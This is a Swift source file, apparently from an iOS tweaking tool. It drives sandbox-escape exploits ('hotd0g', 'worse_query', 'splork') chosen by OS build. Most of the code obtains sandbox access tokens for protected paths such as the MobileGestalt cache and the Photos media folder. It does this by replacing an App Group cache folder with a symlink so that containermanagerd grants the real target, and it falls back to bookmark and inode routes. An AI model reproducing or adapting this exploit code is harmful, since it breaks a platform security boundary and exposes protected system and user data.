import Foundation
import Darwin

enum ExploitKind: String {
    case hotd0gWorse = "hotd0g + worse_query"
    case splork      = "splork (not linked)"
    case unknown     = "unknown"
}

enum SandboxError: Error, LocalizedError {
    case splorkNotLinked
    case grantFailed(String)

    var errorDescription: String? {
        switch self {
        case .splorkNotLinked:    return "splork exploit not linked in this build"
        case .grantFailed(let p): return "cannot grant sandbox access for \(p)"
        }
    }
}

struct SandboxManager {
    static let appGroup = "group.cc.forcequit.splork"

    // Cached state — once MobileGestalt Caches has been granted in this
    // process, subsequent calls return immediately. Extensions live for the
    // whole process lifetime, so the cache never goes stale.
    private static var mgGranted = false
    private static let mgLock = NSLock()

    private static let mgCachesDir =
        "/private/var/containers/Shared/SystemGroup/"
        + "systemgroup.com.apple.mobilegestaltcache/Library/Caches"
    private static let mgPlistPath = mgCachesDir + "/com.apple.MobileGestalt.plist"

    static func currentBuild() -> String {
        var size = 0
        sysctlbyname("kern.osversion", nil, &size, nil, 0)
        guard size > 0 else { return "" }
        var buf = [CChar](repeating: 0, count: size)
        if sysctlbyname("kern.osversion", &buf, &size, nil, 0) == 0 {
            return String(cString: buf)
        }
        return ""
    }

    static func currentExploit() -> ExploitKind {
        let b = currentBuild()
        guard !b.isEmpty else { return .unknown }
        return b <= "24C5037i" ? .hotd0gWorse : .splork
    }

    // MARK: - MobileGestalt grant (symlink route)

    /// Grant access to MobileGestalt's Caches directory.
    ///
    /// Route:
    ///  1. worse_query symlink: replaces `<appGroup>/Library/Caches` with a
    ///     symlink pointing to `mgCachesDir`, then queries containermanagerd
    ///     for the group's part 3. The daemon resolves the symlink and issues
    ///     a token for the real target path.
    ///  2. hd_grant (hotd0g bookmark) — independent route, doesn't rely on
    ///     containermanagerd.
    ///  3. hd_fid_grant (LocalStorage fid=<inode>) — covers paths the sandbox
    ///     hides from stat.
    ///  4. access() verify — sometimes a route succeeds but its reply doesn't
    ///     carry `ok: true`; the extension is already active in-process.
    static func grantMobileGestalt() -> Bool {
        guard currentExploit() != .splork else {
            print("[grant] MobileGestalt: splork not linked")
            return false
        }

        mgLock.lock()
        defer { mgLock.unlock() }

        if mgGranted {
            return true
        }

        // 1. worse_query symlink. alt_flags only on iOS 26 — App Group
        //    container queries need the alternate flag bit there.
        let altFlags = ProcessInfo.processInfo.operatingSystemVersion.majorVersion == 26
        let h = worse_query(mgCachesDir, appGroup, altFlags, false)
        if h > 0 {
            print("[grant] MobileGestalt via worse_query symlink (handle \(h))")
            mgGranted = true
            return true
        }
        print("[grant] worse_query symlink returned \(h)")

        // 2. hotd0g bookmark
        if let r = hd_grant(mgCachesDir), (r["ok"] as? Bool) == true {
            print("[grant] MobileGestalt via hd_grant bookmark")
            mgGranted = true
            return true
        }
        print("[grant] hd_grant bookmark failed")

        // 3. fid namespace
        if let r = hd_fid_grant(mgCachesDir), (r["ok"] as? Bool) == true {
            print("[grant] MobileGestalt via hd_fid_grant")
            mgGranted = true
            return true
        }
        print("[grant] hd_fid_grant failed")

        // 4. Verify — token may have landed despite a route reporting failure.
        if access(mgCachesDir, R_OK) == 0 || access(mgPlistPath, R_OK) == 0 {
            print("[grant] MobileGestalt accessible via access() despite failed routes")
            mgGranted = true
            return true
        }

        print("[grant] MobileGestalt: all routes failed")
        return false
    }

    // MARK: - generic grant

    private static func tryExact(_ path: String) -> Bool {
        // MobileGestalt Caches has its own route — symlink trick is the only
        // reliable path because containermanagerd rejects direct queries for
        // SystemGroup containers.
        if path.contains("systemgroup.com.apple.mobilegestaltcache") {
            return grantMobileGestalt()
        }

        let alt = ProcessInfo.processInfo.operatingSystemVersion.majorVersion >= 26

        if worse_query(path, appGroup, alt, false) > 0 {
            print("[grant] \(path) → worse_query ok")
            return true
        }
        if let r = hd_grant(path), (r["ok"] as? Bool) == true {
            print("[grant] \(path) → hd_grant bookmark ok")
            return true
        }
        if let r = hd_fid_grant(path), (r["ok"] as? Bool) == true {
            print("[grant] \(path) → hd_fid_grant ok")
            return true
        }
        if path.hasPrefix("/private/var/mobile/Media") {
            if let r = hd_photos_grant(path), (r["ok"] as? Bool) == true {
                print("[grant] \(path) → hd_photos_grant ok")
                return true
            }
        }
        return false
    }

    static func grant(_ path: String) throws {
        guard currentExploit() != .splork else { throw SandboxError.splorkNotLinked }
        if tryExact(path) { return }
        let parent = (path as NSString).deletingLastPathComponent
        if !parent.isEmpty && parent != path, tryExact(parent) { return }
        throw SandboxError.grantFailed(path)
    }

    static func grantDirectory(_ dir: String) throws {
        guard currentExploit() != .splork else { throw SandboxError.splorkNotLinked }
        if tryExact(dir) { return }
        throw SandboxError.grantFailed(dir)
    }
}